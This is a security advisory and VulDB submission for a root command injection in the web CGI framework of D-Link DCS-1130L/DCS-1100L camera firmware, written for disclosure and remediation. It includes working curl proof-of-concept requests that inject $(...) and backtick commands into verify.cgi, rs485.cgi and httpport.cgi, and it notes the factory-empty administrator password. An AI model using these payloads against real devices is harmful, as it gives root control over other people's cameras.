# [CVE-TBD] D-Link DCS-1130L v1.08.8707 Authenticated OS Command Injection

## VulDB Submission Fields

- Vendor: D-Link
- Product: DCS-1130L
- Version or Commit: v1.08.8707
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
An OS command injection vulnerability was discovered in D-Link DCS-1130L and DCS-1100L firmware v1.08.8707. The CGI parameter framework used by every shell-based CGI of the web interface, /var/www/cgiMain.sh and /var/www/infMain.sh, parses the request with eval $(urlDecode "$QUERY_STRING") for GET requests and eval $(urlDecode "$PARAMETERS") for application/x-www-form-urlencoded POST requests. The helper binary /bin/urlDecode url-decodes each name=value pair and prints name="value", escaping only the double quote (0x22) and the backslash (0x5C) in the value; the dollar sign, backticks and ${} are left untouched, and the shell therefore performs command substitution when eval re-parses the string. Any authenticated user, including accounts of the low-privileged Users group, can reach /users/verify.cgi or /cgi/logout.cgi, and an administrator account reaches every /cgi/admin/*.cgi and /config/*.cgi handler; lighttpd and all CGI processes run as root, so the injected command executes with root privileges. Reproduction: GET /users/verify.cgi?a=%24(sleep%204) with any valid credentials delays the response by four seconds, and GET /users/verify.cgi?x=%24(id%3E/tmp/proof_guest) makes the device create /tmp/proof_guest containing "uid=0 gid=0", proving root command execution from a low-privileged session. The same defect is reachable through the POST body and through every CGI script that sources the framework. Proposed CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

### Summary

The web interface of the DCS-1130L / DCS-1100L does not parse CGI parameters in C: most
handlers are POSIX shell scripts that share a small framework (`/var/www/cgiMain.sh`,
`/var/www/infMain.sh`). That framework converts the raw query string or POST body into
shell assignments by running `eval $(urlDecode ...)`. `urlDecode` only escapes `"` and
`\`; `$`, backticks and `${}` survive inside the double quotes it emits, so the shell
performs command substitution while `eval` parses the assignment. The result is
authenticated remote command execution as root from any account that can log in to the
web interface - including the low-privileged user role.

### Affected Product and Firmware

| Field | Value |
| --- | --- |
| Vendor | D-Link (device OEM: Alpha Networks) |
| Product | DCS-1130L (Wireless N Network Camera) / DCS-1100L (wired variant, same image) |
| Tested firmware | v1.08.8707 (REVA), release notes dated 2015-05-04 |
| Image file | `DCS-1130L_DCS-1100L_1.08_8707.bin`, 8,026,503 bytes |
| Image SHA-256 | `b472a423b7aa20855fa0b5ebd2508e337fb933c67e43630f3aba196bf5fe1c57` |
| Download SHA-256 | `f3f1f3fc73011ef5352aedad7eeae43cf3ad39845302642d3a2682975a64bf56` (`DCS-1130_REVA_FIRMWARE_1.08.8707.ZIP`) |
| CPU / ABI | ARM (ARMv5TE, EABI, soft-float), Linux, uClibc 0.9.28, lighttpd 1.4.26-devel |
| Filesystem | CramFS root filesystem at offset 0x105987 (6,082,560 bytes) |
| Vulnerable scripts | `/var/www/cgiMain.sh` (680 B, sha256 `60ff4f418758c8fdb7e8281459692805c4d84efaabed69fb1068ae6698169b7b`), `/var/www/infMain.sh` (2,972 B, sha256 `069364b4292a2eea34b4e9fef46f8cefd3873365ee6f754b2f37e5d25c4eca49`) |
| Vulnerable helper | `/bin/urlDecode` (4,696 B, sha256 `6c777028c90fbfb154dd660be6e5941af8e664d2c2b771f5cb2f42c9deeea4b1`) |

### Vulnerability Details and Root Cause

`cgiMain.sh` (`doIt()`) and `infMain.sh` (`doIt()`) contain the same parser:

```sh
if [ "$REQUEST_METHOD" = "POST" ]; then
    if [ "$CONTENT_TYPE" = "application/x-www-form-urlencoded" ]; then
        read PARAMETERS
        if [ "$PARAMETERS" != "" ]; then
            eval $(urlDecode "$PARAMETERS") || exit 1
            __dirty="true"
        fi
    else
        eval $(formData "$CONTENT_TYPE") || exit 1
        __dirty="true"
    fi
elif [ "$REQUEST_METHOD" = "GET" ]; then
    if [ "$QUERY_STRING" != "" ]; then
        eval $(urlDecode "$QUERY_STRING") || exit 1
        __dirty="true"
    fi
fi
```

`/bin/urlDecode` walks the input pair by pair, replaces `+` with a space, decodes
`%XX`, splits the key at `=`, and prints `key="value"`. The value is copied through
`sub_8924` (virtual address `0x8924`), which prefixes a backslash to exactly two bytes:
`"` (`0x22`) and `\` (`0x5C`). Nothing else is quoted:

```
$ /bin/urlDecode 'a=$(sleep 3)&b=2'
a="$(sleep 3)"
b="2"
$ /bin/urlDecode 'a=`id`'
a="`id`"
$ /bin/urlDecode 'a=${PATH}'
a="${PATH}"
```

The output of the command substitution is word-split by the shell and then re-parsed by
`eval`. Double quotes protect against word splitting, not against command substitution,
so `$(...)`, backticks and `${...}` in the request value are executed by the shell that
runs the CGI. `lighttpd` is started as root by `/etc/rc.d/init.d/lighttpd.sh` and
switches to no other user (`server.username` is not configured), so the CGI scripts and
everything they spawn run with uid 0.

Eighteen CGI scripts in the image source one of the two framework files, covering
the whole configuration surface:

```
/var/www/users/verify.cgi            <- . ../infMain.sh    (users: any valid login)
/var/www/config/*.cgi                <- . ../infMain.sh    (httpport, upnp, led, system_reset,
                                                            system_reboot, ddnsproviders, ...)
/var/www/cgi/logout.cgi              <- . ../cgiMain.sh
/var/www/cgi/admin/*.cgi             <- . ../../cgiMain.sh (rs485, pib, update, tools_*, support_*)
```

One representative legitimate handler, `verify.cgi`, is enough to demonstrate the issue:

```sh
onGetSetting() { status="200"; }
onUpdateSetting() { status="400"; }        # reached when a parameter was supplied
onDumpInf()     { infOK / infFail "$status"; }
. ../infMain.sh                            # parser + doIt() + eval
```

### Vulnerable Component / Function / Call Chain

```
HTTP request (GET query string, POST urlencoded body, multipart body)
  -> lighttpd 1.4.26-devel  (mod_cgi, /var/www/cgi/admin/, /config/, /users/, /cgi/)
     -> /var/www/users/verify.cgi  (or any other framework CGI)
        -> . ../infMain.sh
           doIt()
             eval $(urlDecode "$QUERY_STRING")      <- sink, shell re-parse
               /bin/urlDecode main()  @ 0x8A88
                 sub_85C4()  @ 0x85C4  tokenizer
                 sub_87D4()  @ 0x87D4  %XX decode
                 sub_8924()  @ 0x8924  escapes only '"' and '\'
                 printf("%s=\"%s\"\n", key, escaped_value)
             -> /bin/sh -c <eval string>   -> command substitution -> uid 0
```

The same request path exists on the POST branch (`read PARAMETERS` from stdin) and on the
multipart branch (`formData "$CONTENT_TYPE"`), so the flaw is a property of the framework
and not of a single endpoint.

Secondary defect in the same helper: `sub_85C4()` copies the token into a 1,024-byte
stack buffer without a length limit, and `main()` only bounds the escaped value at 1,023
bytes. A parameter name longer than ~1,048 bytes, or a value longer than ~1,024 bytes
before unescaping, overflows `/bin/urlDecode`'s stack frame and kills the helper with
`SIGSEGV` (confirmed; the CGI continues with an empty parameter list). This is a
robustness defect of the helper, not a separately exploitable service crash, and is
listed here only for completeness.

### Authentication Requirements and Attack Conditions

* Any authenticated web user can reach `/users/verify.cgi` and `/cgi/logout.cgi`
  (`auth.require` for `/users/` and `/cgi/` uses `valid-user`, i.e. any entry of the
  htdigest file, including accounts of the low-privileged "Users" group).
* Administrator credentials reach all `/cgi/admin/` and `/config/` handlers, so the same
  primitive is available on the management endpoints as well.
* No CSRF token, no request-body validation and no Origin/Referer check exists on these
  URLs; the injection works with a plain GET request, which also makes it reachable
  through the CSRF weakness reported for this product family.
* The default configuration database shipped in the image (`/etc/db/dbinput.db`)
  contains an empty `HTTPAccount.AdminPasswd` for `_AdminUser=admin`, and
  `/etc/rc.d/init.d/lighttpd.sh` hashes exactly that stored value into the htdigest file
  on every boot, so a unit that was never provisioned is configured with an empty
  administrator password and is effectively unauthenticated.

### Proof of Concept and Reproduction

Emulated device: extracted CramFS root filesystem of v1.08.8707 rehosted with
`qemu-arm` user-mode emulation, the stock `/sbin/lighttpd` binary and the stock shell
CGI scripts, HTTP on port 18080, htdigest authentication reconstructed exactly as
`/etc/rc.d/init.d/lighttpd.sh` builds it.

1. Command-execution proof with a low-privileged account (timing oracle):

```bash
curl -u user:password "http://<device>/users/verify.cgi"                  # 0.24 s
curl -u user:password "http://<device>/users/verify.cgi?a=%24(sleep%204)"  # 4.27 s
curl -u user:password "http://<device>/users/verify.cgi?a=%60sleep%204%60" # 4.27 s
```

2. Root-level side effect with the same low-privileged account:

```bash
curl -u user:password "http://<device>/users/verify.cgi?x=%24(id%3E/tmp/proof_guest)"
```

On the device:

```
# ls -l /tmp/proof_guest
-rw-r--r-- 1 root root 12 /tmp/proof_guest
# cat /tmp/proof_guest
uid=0 gid=0
```

3. The same request through the POST body of the same endpoint:

```bash
curl -u user:password --data-urlencode 'a=$(sleep 4)' http://<device>/users/verify.cgi
```

4. Administrator endpoint (same framework, same sink):

```bash
curl -u admin:password "http://<device>/cgi/admin/rs485.cgi?id=%24(id%3E/tmp/proof_admin)&baudrate=3"
```

`web_event.cgi`, `speaker.cgi` and the video/audio CGI binaries do not use the shell
framework.

### Observed Results and Evidence

| Request | Result |
| --- | --- |
| `GET /users/verify.cgi` (valid user) | HTTP 200, body `group=Users`, 0.24 s |
| `GET /users/verify.cgi?a=%24(sleep%204)` | HTTP 400 (normal answer for a parameterised GET), elapsed 4.27 s |
| `GET /users/verify.cgi?a=%60sleep%204%60` | elapsed 4.27 s |
| `POST /users/verify.cgi` body `a=$(sleep 4)` | elapsed 4.26 s |
| `GET /users/verify.cgi?x=%24(id%3E/tmp/proof_guest)` | `/tmp/proof_guest` created, content `uid=0 gid=0` |
| `GET /cgi/admin/rs485.cgi?id=%24(id%3E/tmp/proof_admin)` (admin) | `/tmp/proof_admin` created, content `uid=0 gid=0` |
| `GET /config/httpport.cgi?x=%24(sleep%203)` (admin) | HTTP 200, 0.40 s -> 3.32 s |
| `GET /config/httpport.cgi?x=%24(id%3E/tmp/proof_httpport)` (admin) | `/tmp/proof_httpport` created, content `uid=0 gid=0` |
| `GET /cgi/logout.cgi?x=%24(sleep%203)` (low-privileged user) | HTTP 200, 1.44 s -> 4.57 s |
| `/bin/urlDecode 'a=$(sleep 3)&b=2'` | prints `a="$(sleep 3)"` - `$()` not escaped |

### Security Impact

Any holder of a valid low-privileged web account (the "Users" group is intended for
viewing only) can execute arbitrary commands as root on the camera, without any further
interaction: read the configuration database (including the administrator password and
Wi-Fi pre-shared key), open a shell, persist across reboots, disable the watchdog, or use
the camera as a network pivot. Administrator credentials provide the same capability
through the management endpoints. The configuration database, the `/opt` mydlink agent
and the firmware-update mechanism are all reachable from that root context.

- CWE-78 (Improper Neutralization of Special Elements used in an OS Command); root
  cause is the missing escaping in `/bin/urlDecode` combined with `eval` of its output in
  `/var/www/cgiMain.sh` and `/var/www/infMain.sh`.
- CVSS 3.1: `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` = 8.8 (High). `PR:L` reflects the
  requirement for any authenticated account; a device still using the factory-default
  empty administrator password is effectively `PR:N`.

### Related CVEs / Novelty Analysis

* **CVE-2017-8408** - command injection in `cgibox`'s SMB "user" parameter
  (`sub_7EAFC` / `sub_7E49C`). Different binary, different function, different sink.
* **CVE-2017-8404 / CVE-2017-8411** - command injection in `libmailutils.so` via the
  e-mail `receiver1` parameter. Different component.
* **CVE-2017-8412** - `mp4ts` verb overflow; **CVE-2017-8413 / 8416** - `dldps2121`
  UDP protocol; **CVE-2017-8414** - `orthrus`; **CVE-2017-8410 / 8405** - `rtspd`;
  **CVE-2017-8415** - `telnetd`. None of them touches the shell CGI framework.
* The 2017 Synopsys review that produced the CVE-2017-84xx batch does not mention
  `urlDecode`, `cgiMain.sh`, `infMain.sh` or `eval`.
* NVD keyword searches for `urlDecode`, `cgiMain`, `urlDecode eval` and the DCS-1130
  product family return no matching record.

The framework-level command injection is not covered by any public advisory found during
this research and has an independent root cause and fix from the known `cgibox` and
`libmailutils` injections.

### Suggested Remediation

* Remove `eval` from the request parser. Read parameters through a fixed mapping of known
  names and assign values without re-parsing (`name=${value}` after a strict allow-list
  check per field), or use a small C/CGI parser instead of shell evaluation.
* Make `/bin/urlDecode` quote `$`, `` ` ``, `\` and `"` (or emit single-quoted values with
  proper `'\''` escaping) so its output is safe to evaluate; additionally bound the
  destination buffers in `sub_85C4()`.
* Enforce a per-field length and character whitelist in each CGI before using values.
* Do not run the web server and CGI scripts as root; drop privileges to an unprivileged
  user and restrict access to the configuration database and the `/tmp/agent` FIFO.

### Disclosure Status

- [x] Isolated-environment (firmware rehosting) verification complete
- [x] Vendor notification handled by the team before public submission
- [ ] CVE requested via VulDB submission (pending)
